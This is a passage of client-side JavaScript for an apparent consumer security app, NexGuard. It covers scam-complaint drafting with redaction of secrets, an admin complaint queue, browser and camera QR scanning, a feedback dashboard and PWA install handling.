      ${userClaims.evidence_notes ? `<p class="complaint-fact-description"><strong>Local evidence noted:</strong> ${escapeHTML(userClaims.evidence_notes)}</p>` : ''}
    </div>
    <div class="complaint-fact-card">
      <span class="complaint-fact-badge ${scanFacts ? 'verified' : ''}">NexGuard-checked facts</span>
      ${scanFacts ? `
        <h4>${escapeHTML(scanFacts.scan_id)} (${escapeHTML(scanFacts.target_type)})</h4>
        <p><strong>Checked target:</strong> ${escapeHTML(scanFacts.target_name || '')}</p>
        <p><strong>Status:</strong> ${escapeHTML(scanFacts.status || '')} · <strong>Risk:</strong> ${escapeHTML(scanFacts.risk_level || '')} (${escapeHTML(scanFacts.coverage_summary || '')})</p>
        ${scanFacts.partial_result ? '<p><strong>Coverage note:</strong> Partial scan — some checks did not run; "no detection" does not prove safety.</p>' : ''}
        ${scanFacts.sha256 ? `<p><strong>SHA-256:</strong> <code>${escapeHTML(scanFacts.sha256)}</code></p>` : ''}
        ${scanFacts.findings?.length ? `<ul>${scanFacts.findings.map(f => `<li>[${escapeHTML(String(f.severity || 'info').toUpperCase())}] ${escapeHTML(f.title || '')}</li>`).join('')}</ul>` : '<p>No static or feed detections recorded in completed checks ("no detection" does not prove safety).</p>'}
      ` : '<h4>No NexGuard scan attached</h4><p>NexGuard did not inspect the identifier or events on the left. Only your own statements are included.</p>'}
    </div>
  </div>`;
}
function renderChecklistAndChannelsHTML(checklist, channels) {
  return `<div class="complaint-checklist">
    <h4>Evidence checklist (keep on your device — never upload here)</h4>
    <ul class="complaint-checklist-items">${(checklist || []).map(item => `<li><label><input type="checkbox"><span>${escapeHTML(item)}</span></label></li>`).join('')}</ul>
  </div>
  <div class="complaint-channels">
    <h4>Official reporting channels (user-initiated handoff)</h4>
    <ul class="complaint-channel-list">${(channels || []).map(ch => {
      const safeUrl = safeHttpUrl(ch.url);
      return `<li><strong>${escapeHTML(ch.name)}</strong>${safeUrl ? ` — <a class="text-link" href="${escapeHTML(safeUrl)}" target="_blank" rel="noopener noreferrer">Open official portal ↗</a>` : ''}<br>${escapeHTML(ch.note)}</li>`;
    }).join('')}</ul>
    <ol class="channel-handoff-steps">
      <li>Review and customize your text draft, then copy or download it locally.</li>
      <li>Open the official portal yourself using the link above (outside India, use your local police cyber unit or national CERT).</li>
      <li>Complete login, identity verification, and any official OTP entry directly on that official portal, attach your local evidence files there, and save your acknowledgment number.</li>
    </ol>
    <p class="fine-print">NexGuard never submits reports or contacts authorities on your behalf, and never promises fast or guaranteed resolution.</p>
  </div>`;
}
function attachDraftCopyDownloadHandlers(rootEl, textareaSel, copySel, downloadSel, errorSel, filename, copyMsg) {
  const redactBox = () => {
    const ta = $(textareaSel, rootEl);
    if (ta) ta.value = redactSensitiveText(ta.value);
  };
  $(copySel, rootEl)?.addEventListener('click', () => {
    const txt = $(textareaSel, rootEl).value;
    if (hasSensitiveSecret(txt)) {
      showSecretRedactionError(errorSel, 'Remove passwords, PINs, OTPs, CVVs, or card numbers before copying.', redactBox);
      return;
    }
    setFormError(errorSel, '');
    copyText(txt, copyMsg);
  });
  $(downloadSel, rootEl)?.addEventListener('click', () => {
    const txt = $(textareaSel, rootEl).value;
    if (hasSensitiveSecret(txt)) {
      showSecretRedactionError(errorSel, 'Remove passwords, PINs, OTPs, CVVs, or card numbers before downloading.', redactBox);
      return;
    }
    setFormError(errorSel, '');
    downloadTextFile(filename, txt);
    toast('Draft downloaded (.txt).');
  });
}
let pendingComplaintPayload = null;
function showComplaintReview(payload) {
  pendingComplaintPayload = payload;
  const el = $('#complaintReviewPanel');
  const { guidance, scanFacts, draft } = buildLocalComplaintPreview(payload);
  el.hidden = false;
  $('#complaintResult').hidden = true;
  el.innerHTML = `<div class="panel-heading"><div><p class="eyebrow">STEP 2 · REVIEW &amp; EDIT BEFORE SAVING OR COPYING</p><h3>Inspect claims vs. NexGuard scan facts</h3></div><span class="step-chip">NOT SAVED YET</span></div>
    <p class="fine-print">Nothing has been stored or copied yet. Edit your draft below, check off your local evidence, and either copy/download locally or save a private tracking record.</p>
    ${renderFactsComparisonHTML(guidance.label, payload, scanFacts)}
    ${renderChecklistAndChannelsHTML(guidance.checklist, guidance.channels)}
    <label class="field-label" for="complaintPreviewDraft">Editable report draft (review and customize before copying, downloading, or saving)</label>
    <textarea class="text-input complaint-draft" id="complaintPreviewDraft" rows="16" maxlength="12000">${escapeHTML(draft)}</textarea>
    <p class="fine-print">Keep this text-only and never include OTPs, passwords, PINs, CVVs, or full card numbers. Evidence stays on your device.</p>
    <p class="form-error" id="complaintReviewError" role="alert" hidden></p>
    <div class="button-row">
      ${capabilities.complaintsSubmit ? '<button class="btn btn-primary btn-small" type="button" id="complaintSaveButton">Save private draft &amp; get tracking code</button>' : '<span class="fine-print">Server saving is disabled without a durable database — copy or download your draft locally.</span>'}
      <button class="btn btn-secondary btn-small" type="button" data-copy-preview>Copy draft</button>
      <button class="btn btn-secondary btn-small" type="button" data-download-preview>Download draft (.txt)</button>
      <button class="btn btn-secondary btn-small" type="button" data-edit-complaint>Edit form details</button>
    </div>`;
  attachDraftCopyDownloadHandlers(el, '#complaintPreviewDraft', '[data-copy-preview]', '[data-download-preview]', '#complaintReviewError', 'nexguard-incident-draft.txt', 'Reviewed draft copied.');
  $('[data-edit-complaint]', el)?.addEventListener('click', () => {
    el.hidden = true;
    pendingComplaintPayload = null;
    $('#complaintForm').scrollIntoView({ behavior: reduceMotion() ? 'auto' : 'smooth', block: 'start' });
    $('#complaintIdentifier')?.focus();
  });
  $('#complaintSaveButton', el)?.addEventListener('click', async () => {
    if (!pendingComplaintPayload) return;
    const editedDraft = $('#complaintPreviewDraft', el).value;
    if (editedDraft.length > 12000) {
      setFormError('#complaintReviewError', 'Keep the edited draft under 12,000 characters.');
      return;
    }
    if (hasSensitiveSecret(editedDraft, pendingComplaintPayload.suspect_identifier, pendingComplaintPayload.description, pendingComplaintPayload.evidence_notes, pendingComplaintPayload.loss_amount)) {
      showSecretRedactionError('#complaintReviewError', 'Remove passwords, PINs, OTPs, CVVs, or payment card numbers before saving.', () => {
        $('#complaintPreviewDraft', el).value = redactSensitiveText(editedDraft);
        ['suspect_identifier', 'description', 'evidence_notes', 'loss_amount'].forEach(k => {
          pendingComplaintPayload[k] = redactSensitiveText(pendingComplaintPayload[k] || '');
        });
        ['complaintIdentifier', 'complaintDescription', 'complaintEvidence', 'complaintLoss'].forEach(id => {
          const input = $(`#${id}`);
          if (input) input.value = redactSensitiveText(input.value);
        });
      });
      return;
    }
    const saveBtn = $('#complaintSaveButton', el);
    saveBtn.disabled = true; saveBtn.textContent = 'Saving…';
    setFormError('#complaintReviewError', '');
    try {
      const requestBody = { ...pendingComplaintPayload, edited_draft: editedDraft };
      const result = await apiRequest('/api/complaints', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(requestBody) });
      el.hidden = true;
      $('#complaintForm').reset();
      updateComplaintCategoryPrompts();
      populateComplaintScanOptions();
      $('#trackReference').value = result.complaint.reference;
      $('#trackToken').value = result.tracking_token;
      showComplaintResult(result.complaint, result.tracking_token, editedDraft, result.email_delivery);
      pendingComplaintPayload = null;
    } catch (err) {
      const message = friendlyError(err); setFormError('#complaintReviewError', message); if (!err.network) toast(message);
    } finally {
      if (saveBtn.isConnected) { saveBtn.disabled = false; saveBtn.textContent = 'Save private draft & get tracking code'; }
    }
  });
  el.scrollIntoView({ behavior: reduceMotion() ? 'auto' : 'smooth', block: 'nearest' });
}
function showComplaintResult(complaint, trackingToken = '', editedDraft = '', emailDelivery = '') {
  const el = $('#complaintResult');
  const guidance = complaint.guidance || COMPLAINT_CATEGORY_GUIDANCE[complaint.category] || COMPLAINT_CATEGORY_GUIDANCE.other;
  const userClaims = complaint.user_claims || {};
  const timeline = (complaint.timeline || []).map(item => `<li><strong>${escapeHTML(COMPLAINT_STATUS_LABELS[item.status] || item.status)}</strong><span>${escapeHTML(new Date(item.created_at).toLocaleString())}</span>${item.note ? `<p>${escapeHTML(item.note)}</p>` : ''}</li>`).join('');
  el.hidden = false;
  el.innerHTML = `<div class="panel-heading"><div><p class="eyebrow">COMPLAINT ${escapeHTML(complaint.reference)}</p><h3>${escapeHTML(COMPLAINT_STATUS_LABELS[complaint.status] || complaint.status)}</h3></div><span class="step-chip">${escapeHTML(complaint.category.replaceAll('_', ' '))}</span></div>
    <p class="form-success" role="status">${emailDelivery === 'sent' ? 'Your report was saved and an email copy was sent to the NexGuard team.' : emailDelivery === 'failed' ? 'Your report was saved, but the email copy could not be sent to the team.' : 'Your report was received and saved.'} Review your editable draft before submitting it to an official service.</p>
    ${trackingToken ? `<div class="tracking-secret"><strong>Save this private tracking code now. It is shown only once.</strong><code>${escapeHTML(trackingToken)}</code><button class="btn btn-secondary btn-small" type="button" data-copy-tracking>Copy code</button></div>` : ''}
    ${complaint.status_note ? `<p>${escapeHTML(complaint.status_note)}</p>` : ''}
    ${renderFactsComparisonHTML(complaint.category_label || guidance.label, userClaims, complaint.scan_facts || null)}
    <ol class="complaint-timeline">${timeline}</ol>
    <label class="field-label" for="complaintDraftText">Editable report draft</label><textarea class="text-input complaint-draft" id="complaintDraftText" rows="16">${escapeHTML(editedDraft || complaint.draft || '')}</textarea>
    <p class="form-error" id="complaintResultError" role="alert" hidden></p>
    <div class="button-row"><button class="btn btn-secondary btn-small" type="button" data-copy-draft>Copy draft</button><button class="btn btn-secondary btn-small" type="button" data-download-draft>Download draft (.txt)</button><button class="btn btn-secondary btn-small" type="button" data-delete-complaint>Delete complaint</button></div>
    ${renderChecklistAndChannelsHTML(guidance.evidence_checklist || guidance.checklist, guidance.official_channels || guidance.channels)}
    <p class="fine-print">This draft separates your statements from any NexGuard scan record and is not an official government complaint. Review every detail, open the official portal yourself, and never enter OTPs or card PINs in NexGuard.</p>`;
  $('[data-copy-tracking]', el)?.addEventListener('click', () => copyText(trackingToken, 'Tracking code copied. Keep it private.'));
  attachDraftCopyDownloadHandlers(el, '#complaintDraftText', '[data-copy-draft]', '[data-download-draft]', '#complaintResultError', `${complaint.reference.toLowerCase()}-draft.txt`, 'Draft copied.');
  $('[data-delete-complaint]', el)?.addEventListener('click', async () => {
    const token = trackingToken || $('#trackToken')?.value.trim();
    if (!token) { toast('Enter your private tracking code first to delete this complaint.'); return; }
    if (!window.confirm(`Delete complaint ${complaint.reference} permanently?`)) return;
    try {
      await apiRequest('/api/complaints/status', { method: 'DELETE', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ reference: complaint.reference, tracking_token: token }) });
      el.hidden = true; el.replaceChildren();
      $('#trackReference').value = ''; $('#trackToken').value = '';
      toast('Complaint record deleted.');
    } catch (err) { toast(friendlyError(err)); }
  });
  el.scrollIntoView({ behavior: reduceMotion() ? 'auto' : 'smooth', block: 'nearest' });
}

$('#complaintCategory')?.addEventListener('change', updateComplaintCategoryPrompts);
['input', 'change'].forEach(evt => {
  $('#complaintForm')?.addEventListener(evt, () => {
    if (!pendingComplaintPayload) return;
    pendingComplaintPayload = null;
    const rev = $('#complaintReviewPanel');
    if (rev && !rev.hidden) {
      rev.hidden = true;
      toast('Form changed. Review the updated draft before copying or saving.');
    }
  });
});

$('#complaintForm').addEventListener('submit', event => {
  event.preventDefault();
  const form = event.currentTarget;
  if (!form.reportValidity()) return;
  setFormError('#complaintError', '');
  const payload = Object.fromEntries(new FormData(form).entries());
  payload.consent = form.elements.consent.checked;
  if (hasSensitiveSecret(payload.suspect_identifier, payload.description, payload.evidence_notes, payload.loss_amount)) {
    showSecretRedactionError('#complaintError', 'Detected a numeric OTP/PIN, password value, CVV, or payment card number. Redact it before continuing.', () => {
      ['complaintIdentifier', 'complaintDescription', 'complaintEvidence', 'complaintLoss'].forEach(id => {
        const input = $(`#${id}`);
        if (input) input.value = redactSensitiveText(input.value);
      });
    });
    return;
  }
  showComplaintReview(payload);
});

$('#complaintTrackForm').addEventListener('submit', async event => {
  event.preventDefault();
  if (!capabilities.complaintsSubmit) {
    setFormError('#trackError', 'Complaint tracking is disabled in static demo mode (no durable database configured).');
    return;
  }
  const form = event.currentTarget;
  if (!form.reportValidity()) return;
  const button = $('#trackSubmitButton'); button.disabled = true; button.textContent = 'Checking…';
  setFormError('#trackError', '');
  const payload = Object.fromEntries(new FormData(form).entries());
  try {
    const result = await apiRequest('/api/complaints/status', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(payload) });
    if ($('#complaintReviewPanel')) $('#complaintReviewPanel').hidden = true;
    showComplaintResult(result.complaint);
  } catch (err) {
    const message = friendlyError(err); setFormError('#trackError', message); if (!err.network) toast(message);
  } finally { button.disabled = false; button.textContent = 'Check status'; }
});

let complaintAdminToken = '';
async function loadComplaintAdminQueue() {
  const list = $('#complaintAdminList');
  setFormError('#complaintAdminError', '');
  if (!complaintAdminToken) { setFormError('#complaintAdminError', 'Enter the staff token configured on the server.'); return; }
  list.textContent = 'Loading complaints…';
  const status = $('#complaintAdminFilter').value;
  try {
    const query = status ? `?status=${encodeURIComponent(status)}` : '';
    const data = await apiRequest(`/api/admin/complaints${query}`, { headers: { 'X-Admin-Token': complaintAdminToken } });
    if (!data.complaints?.length) { list.textContent = 'No complaints in this queue.'; return; }
    list.innerHTML = data.complaints.map(c => `<article class="complaint-admin-card" data-complaint="${escapeHTML(c.reference)}">
      <div class="panel-heading"><div><p class="eyebrow">${escapeHTML(c.reference)} · ${escapeHTML(c.category.replaceAll('_', ' '))}</p><h3>${escapeHTML(COMPLAINT_STATUS_LABELS[c.status] || c.status)}</h3></div><span class="fine-print">${escapeHTML(new Date(c.created_at).toLocaleString())}</span></div>
      <p><strong>Identifier:</strong> ${escapeHTML(c.suspect_identifier)}</p><p><strong>Incident:</strong> ${escapeHTML(c.incident_date || 'Not provided')}</p>
      <p class="complaint-admin-description">${escapeHTML(c.description)}</p>
      ${c.loss_amount ? `<p><strong>Reported loss:</strong> ${escapeHTML(c.loss_amount)}</p>` : ''}${c.evidence_notes ? `<p><strong>Evidence notes:</strong> ${escapeHTML(c.evidence_notes)}</p>` : ''}${c.contact_email ? `<p><strong>Contact:</strong> ${escapeHTML(c.contact_email)}</p>` : ''}
      <label class="field-label">Update status<select class="text-input" data-admin-status>${Object.entries(COMPLAINT_STATUS_LABELS).map(([key,label]) => `<option value="${key}" ${key === c.status ? 'selected' : ''}>${escapeHTML(label)}</option>`).join('')}</select></label>
      <label class="field-label">User-visible update note<textarea class="text-input" data-admin-note maxlength="500" placeholder="Optional status message"></textarea></label>
      <button class="btn btn-secondary btn-small" type="button" data-admin-save>Save update</button></article>`).join('');
    $$('[data-admin-save]', list).forEach(button => button.addEventListener('click', async event => {
      const saveButton = event.currentTarget;
      const card = event.currentTarget.closest('[data-complaint]');
      saveButton.disabled = true; saveButton.textContent = 'Saving…';
      try {
        await apiRequest(`/api/admin/complaints/${encodeURIComponent(card.dataset.complaint)}`, {
          method: 'PATCH', headers: { 'Content-Type': 'application/json', 'X-Admin-Token': complaintAdminToken },
          body: JSON.stringify({ status: $('[data-admin-status]', card).value, note: $('[data-admin-note]', card).value.trim() })
        });
        toast('Complaint status updated.');
        await loadComplaintAdminQueue();
      } catch (err) {
        setFormError('#complaintAdminError', friendlyError(err));
        saveButton.disabled = false; saveButton.textContent = 'Save update';
      }
    }));
  } catch (err) {
    list.replaceChildren(); setFormError('#complaintAdminError', friendlyError(err));
  }
}
$('#complaintAdminForm').addEventListener('submit', async event => {
  event.preventDefault();
  complaintAdminToken = $('#complaintAdminToken').value;
  await loadComplaintAdminQueue();
});
$('#complaintAdminFilter').addEventListener('change', () => {
  if (complaintAdminToken) loadComplaintAdminQueue();
});
$('#supportAdminLoad')?.addEventListener('click', async () => {
  complaintAdminToken = $('#complaintAdminToken').value;
  const list = $('#supportAdminList');
  setFormError('#complaintAdminError', '');
  if (!complaintAdminToken) { setFormError('#complaintAdminError', 'Enter the staff token configured on the server.'); return; }
  list.textContent = 'Loading support messages…';
  try {
    const data = await apiRequest('/api/admin/support', { headers: { 'X-Admin-Token': complaintAdminToken } });
    const msgs = data.messages || [];
    list.innerHTML = msgs.length ? msgs.map(m => `<article class="complaint-admin-card"><div class="panel-heading"><div><p class="eyebrow">${escapeHTML(m.topic)}</p><h3>${escapeHTML(m.name)} (${escapeHTML(m.email)})</h3></div><span class="fine-print">${escapeHTML(new Date(m.created_at).toLocaleString())}</span></div><p class="complaint-admin-description">${escapeHTML(m.message)}</p></article>`).join('') : 'No support messages stored.';
  } catch (err) {
    list.replaceChildren(); setFormError('#complaintAdminError', friendlyError(err));
  }
});

// When reduced motion is requested, keep poster images and do not autoplay background videos.
const reducedMotion = window.matchMedia('(prefers-reduced-motion: reduce)');


renderHistory();
showRoute(readHashRoute(), false).then(() => {
  if (state.route === 'home') heroVisual.start();
  runReveal(shownPage);
  scrollToPageTarget(readHashSubtarget());
});
restoreAccount();

/* ---- QR Code Scanner (browser-only image decoding + device camera) ---- */
const QR_IMAGE_EXTENSIONS = new Set(['PNG', 'JPG', 'JPEG', 'WEBP', 'GIF', 'BMP']);
const QR_MAX_IMAGE_BYTES = 8_000_000;
const QR_IMAGE_ERROR_TEXT = {
  DECODER_UNAVAILABLE: 'This browser does not have a QR decoder available. Update the browser or type the link into URL Scanner.',
  IMAGE_UNREADABLE: 'This image could not be decoded. Try a clear PNG, JPG, WEBP, GIF, or BMP image.',
  IMAGE_TOO_LARGE: 'The image dimensions are too large for safe browser decoding. Crop it around the QR code and try again.',
  MULTIPLE_CODES: 'This image contains multiple QR codes. Crop it so only one code is visible.',
  NO_CODE: 'No QR code was found. Try a sharper image with the full code in frame.'
};

function resetQrSelection(message) {
  state.chosenQr = null;
  if ($('#qrInput')) $('#qrInput').value = '';
  if ($('#qrFileSummary')) $('#qrFileSummary').hidden = true;
  if ($('#qrResult')) $('#qrResult').hidden = true;
  if (message) toast(message);
}
function handleQrFile(file) {
  if (!file) return;
  if (!capabilities.capabilitiesConfirmed) {
    resetQrSelection('QR scan capability could not be confirmed from the backend yet.');
    return;
  }
  if (!capabilities.qrScan) {
    resetQrSelection('QR checks need a configured NexGuard backend.');
    return;
  }
  if (file.size <= 0) {
    resetQrSelection('The selected QR image is empty (0 bytes).');
    return;
  }
  if (file.size > QR_MAX_IMAGE_BYTES) {
    resetQrSelection(`QR image exceeds the 8 MB browser decoding limit (${formatSize(file.size)}).`);
    return;
  }
  const ext = getExtension(file.name);
  if (!QR_IMAGE_EXTENSIONS.has(ext)) {
    resetQrSelection('Select a valid QR image (PNG, JPG, WEBP, GIF, or BMP).');
    return;
  }
  state.chosenQr = file;
  $('#qrFileSummary').hidden = false;
  $('#qrSelectedName').textContent = file.name;
  $('#qrSelectedDetails').textContent = `${ext} image · ${formatSize(file.size)}`;
  $('#qrResult').hidden = true;
}

$('#qrInput')?.addEventListener('change', event => handleQrFile(event.target.files[0]));
$('#removeQrFile')?.addEventListener('click', () => {
  state.chosenQr = null;
  $('#qrInput').value = '';
  $('#qrFileSummary').hidden = true;
  $('#qrResult').hidden = true;
});

const qrDropZone = $('#qrDropZone');
if (qrDropZone) {
  ['dragenter', 'dragover'].forEach(name => qrDropZone.addEventListener(name, event => { event.preventDefault(); qrDropZone.classList.add('dragover'); }));
  ['dragleave', 'drop'].forEach(name => qrDropZone.addEventListener(name, event => { event.preventDefault(); qrDropZone.classList.remove('dragover'); }));
  qrDropZone.addEventListener('drop', event => handleQrFile(event.dataTransfer.files[0]));
}

async function submitQrBlob(blob, filename = 'qr-capture.png') {
  if (!capabilities.capabilitiesConfirmed || !capabilities.qrScan) {
    renderResultError('QR', 'QR checks need a confirmed backend.', { error_code: 'QR_BACKEND_UNAVAILABLE' });
    return;
  }
  let source = null;
  let objectUrl = '';
  try {
    if (typeof createImageBitmap === 'function') {
      source = await createImageBitmap(blob);
    } else {
      objectUrl = URL.createObjectURL(blob);
      source = new Image();
      source.src = objectUrl;
      await source.decode();
    }
    const decoded = await window.NexGuardQrDecoder.decodeQr(source);
    if (!decoded.ok) {
      renderResultError('QR', QR_IMAGE_ERROR_TEXT[decoded.error] || QR_IMAGE_ERROR_TEXT.IMAGE_UNREADABLE,
        { error_code: decoded.error });
      return;
    }
    await submitQrContent(decoded.content, 'browser_image', filename);
  } catch {
    renderResultError('QR', QR_IMAGE_ERROR_TEXT.IMAGE_UNREADABLE, { error_code: 'IMAGE_UNREADABLE' });
  } finally {
    if (typeof source?.close === 'function') source.close();
    if (objectUrl) URL.revokeObjectURL(objectUrl);
  }
}

async function submitQrContent(content, source, historyLabel = 'QR code') {
  if (state.busy) return;
  const el = $('#qrResult');
  setBusyUI(true);
  let reel = null;
  try {
    el.hidden = false; el.dataset.tone = 'idle';
    el.innerHTML = buildScanMotionMarkup('QR', `Analyzing ${historyLabel || 'decoded QR payload'}`);
    reel = startScanMotionReel(el, 'QR');
    if (typeof el.scrollIntoView === 'function') {
      el.scrollIntoView({ behavior: reduceMotion() ? 'auto' : 'smooth', block: 'nearest' });
    }
    const data = await apiRequest('/api/scan/qr', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        content,
        source,
        allow_external_lookups: $('#qrExternalConsent')?.checked === true
      })
    });
    reel.markBackendReady();
    await reel.waitForReel();
    renderResult('QR', data);
    if (state.user && data.scan_id) { try { await loadServerHistory(); } catch { /* optional */ } }
    else addHistory(data.target_name || historyLabel, 'QR', historyStatusForScan(data), data.risk_level, {
      externalConsented: data.external_lookups ? Boolean(data.external_lookups.consented) : null
    });
  } catch (err) {
    if (reel) reel.stop();
    stopScanStageTicker(el);
    renderResultError('QR', friendlyError(err), err);
  } finally {
    if (reel) reel.stop();
    stopScanStageTicker(el);
    setBusyUI(false);
  }
}

$('#scanQrImageButton')?.addEventListener('click', async () => {
  if (!capabilities.capabilitiesConfirmed || !capabilities.qrScan) {
    toast('QR checks need a confirmed backend.');
    return;
  }
  if (!state.chosenQr) { toast('Choose a QR image or scan with your camera first.'); return; }
  submitQrBlob(state.chosenQr, state.chosenQr.name);
});

function stopQrCamera() {
  if (state.qrStream) {
    state.qrStream.getTracks().forEach(t => t.stop());
    state.qrStream = null;
  }
  const video = $('#qrCameraVideo');
  if (video) video.srcObject = null;
  if ($('#qrCameraWrap')) $('#qrCameraWrap').hidden = true;
  if ($('#startQrCameraButton')) $('#startQrCameraButton').hidden = false;
  if ($('#stopQrCameraButton')) $('#stopQrCameraButton').hidden = true;
}

$('#startQrCameraButton')?.addEventListener('click', async () => {
  if (!capabilities.capabilitiesConfirmed || !capabilities.qrScan) {
    toast('QR scanning requires a configured NexGuard backend.');
    return;
  }
  if (!navigator.mediaDevices?.getUserMedia) {
    toast('Camera access is not supported in this browser. Select a QR image instead.');
    return;
  }
  try {
    state.qrStream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: 'environment' } });
    const video = $('#qrCameraVideo');
    video.srcObject = state.qrStream;
    $('#qrCameraWrap').hidden = false;
    $('#startQrCameraButton').hidden = true;
    $('#stopQrCameraButton').hidden = false;
    $('#qrCameraStatus').textContent = 'Camera ready. Hold a single QR code steady and click Capture & scan frame.';
  } catch {
    toast('Could not access camera. Check permissions or select a QR image.');
  }
});

$('#stopQrCameraButton')?.addEventListener('click', stopQrCamera);

$('#captureQrFrameButton')?.addEventListener('click', async () => {
  const video = $('#qrCameraVideo');
  const canvas = $('#qrCameraCanvas');
  if (!video || !video.videoWidth) { toast('Camera is still starting up.'); return; }
  canvas.width = video.videoWidth;
  canvas.height = video.videoHeight;
  canvas.getContext('2d').drawImage(video, 0, 0, canvas.width, canvas.height);

  const decoded = await window.NexGuardQrDecoder.decodeQr(canvas);
  if (!decoded.ok) {
    renderResultError('QR', QR_IMAGE_ERROR_TEXT[decoded.error] || QR_IMAGE_ERROR_TEXT.IMAGE_UNREADABLE,
      { error_code: decoded.error });
    return;
  }
  stopQrCamera();
  submitQrContent(decoded.content, 'browser_camera', 'Camera QR');
});

/* ---- Feedback Quality Dashboard ---- */
async function loadFeedbackDashboard() {
  const btn = $('#refreshFeedbackButton');
  if (!capabilities.feedback) {
    const bars = $('#feedbackCategoryBars');
    if (bars) bars.innerHTML = '<p class="muted-copy">Feedback quality metrics require a live NexGuard backend with persistent storage.</p>';
    return;
  }
  if (btn) { btn.disabled = true; btn.textContent = 'Refreshing…'; }
  try {
    const data = await apiRequest('/api/feedback/summary');
    $('#fbTotalCount').textContent = String(data.total || 0);
    const byCat = Object.fromEntries((data.categories || []).map(c => [c.category, c]));
    $('#fbHelpfulCount').textContent = String(byCat.helpful_report?.count || 0);
    $('#fbFalsePositiveCount').textContent = String(byCat.false_positive?.count || 0);
    $('#fbFalseNegativeCount').textContent = String(byCat.false_negative?.count || 0);

    const bars = $('#feedbackCategoryBars');
    if (bars) {
      bars.innerHTML = (data.categories || []).map(c => {
        const cnt = Number(c.count) || 0;
        const pct = Math.max(0, Math.min(100, Number(c.percentage) || 0));
        return `
        <div class="feedback-bar-row">
          <div class="feedback-bar-head"><span>${escapeHTML(FEEDBACK_LABELS[c.category] || c.category)}</span><strong>${cnt} (${pct}%)</strong></div>
          <div class="feedback-track"><span style="width:${pct}%"></span></div>
        </div>
      `;
      }).join('');
    }
    const recent = $('#feedbackRecentList');
    if (recent) recent.textContent = 'Individual feedback notes are private and are not shown here. This dashboard displays aggregate category counts only.';
  } catch (err) {
    toast(friendlyError(err));
  } finally {
    if (btn) { btn.disabled = false; btn.textContent = 'Refresh'; }
  }
}

$('#refreshFeedbackButton')?.addEventListener('click', loadFeedbackDashboard);

/* ---- PWA Install & Service Worker + Connectivity Status ---- */
(() => {
  if ('serviceWorker' in navigator) {
    window.addEventListener('load', () => {
      navigator.serviceWorker.register('/sw.js', { scope: '/' }).catch(() => {});
    });
  }

  let deferredInstallPrompt = null;
  const headerInstallBtn = $('#pwaInstallButton');
  const heroInstallBtn = $('#homeInstallButton');
  const installModal = $('#pwaInstallModal');
  const directBox = $('#pwaModalDirectBox');
  const directInstallBtn = $('#pwaModalDirectInstall');
  const iframeNotice = $('#pwaIframeNotice');
  const offlineBanner = $('#offlineBanner');

  function isAppInstalled() {
    return (
      window.matchMedia?.('(display-mode: standalone)').matches ||
      window.navigator?.standalone === true
    );
  }

  function refreshInstallVisibility() {
    const installed = isAppInstalled();
    if (headerInstallBtn) headerInstallBtn.hidden = installed;
    if (heroInstallBtn) heroInstallBtn.hidden = installed;
    if (directBox) directBox.hidden = !deferredInstallPrompt || installed;
    if (iframeNotice) {
      let inIframe = false;
      try { inIframe = window.self !== window.top; } catch { inIframe = true; }
      iframeNotice.hidden = !inIframe || installed;
    }
  }

  async function triggerInstallOrGuide() {
    if (deferredInstallPrompt) {
      try {
        await deferredInstallPrompt.prompt();
        const choice = await deferredInstallPrompt.userChoice;
        if (choice?.outcome === 'accepted') {
          deferredInstallPrompt = null;
          refreshInstallVisibility();
          if (installModal) installModal.hidden = true;
          toast('NexGuard app installed!');
          return;
        }
      } catch {
        // fall through to guided modal
      }
    }
    refreshInstallVisibility();
    if (installModal) installModal.hidden = false;
  }

  window.addEventListener('beforeinstallprompt', (event) => {
    event.preventDefault();
    deferredInstallPrompt = event;
    refreshInstallVisibility();
  });

  window.addEventListener('appinstalled', () => {
    deferredInstallPrompt = null;
    if (installModal) installModal.hidden = true;
    refreshInstallVisibility();
    toast('NexGuard added to your home screen.');
  });

  headerInstallBtn?.addEventListener('click', triggerInstallOrGuide);
  heroInstallBtn?.addEventListener('click', triggerInstallOrGuide);
  directInstallBtn?.addEventListener('click', triggerInstallOrGuide);

  const closeModal = () => { if (installModal) installModal.hidden = true; };
  $('#pwaInstallClose')?.addEventListener('click', closeModal);
  $('#pwaInstallDone')?.addEventListener('click', closeModal);
  installModal?.addEventListener('click', (event) => {
    if (event.target === installModal) closeModal();
  });
  window.addEventListener('keydown', (event) => {
    if (event.key === 'Escape' && installModal && !installModal.hidden) closeModal();
  });

  $('#pwaCopyUrlBtn')?.addEventListener('click', () => {
    copyText(window.location.origin + '/', 'App URL copied! Paste it into Chrome or Safari to install.');
  });

  function updateOnlineState() {
    if (!offlineBanner) return;
    offlineBanner.hidden = navigator.onLine !== false;
  }
  window.addEventListener('online', updateOnlineState);
  window.addEventListener('offline', updateOnlineState);
  updateOnlineState();
  refreshInstallVisibility();
})();

